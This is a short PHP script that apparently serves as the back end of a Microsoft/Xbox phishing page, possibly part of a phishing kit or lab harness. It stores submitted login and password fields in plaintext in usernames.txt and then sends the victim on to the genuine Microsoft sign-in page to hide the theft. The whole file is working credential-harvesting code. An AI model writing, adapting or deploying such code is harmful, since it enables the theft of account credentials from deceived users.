<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }

file_put_contents(pretext_data_dir() . "/usernames.txt", "Xbox/Microsoft Username: " . ($_POST['login'] ?? '') . " Pass: " . ($_POST['passwd'] ?? '') . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://login.live.com/login.srf');
exit();
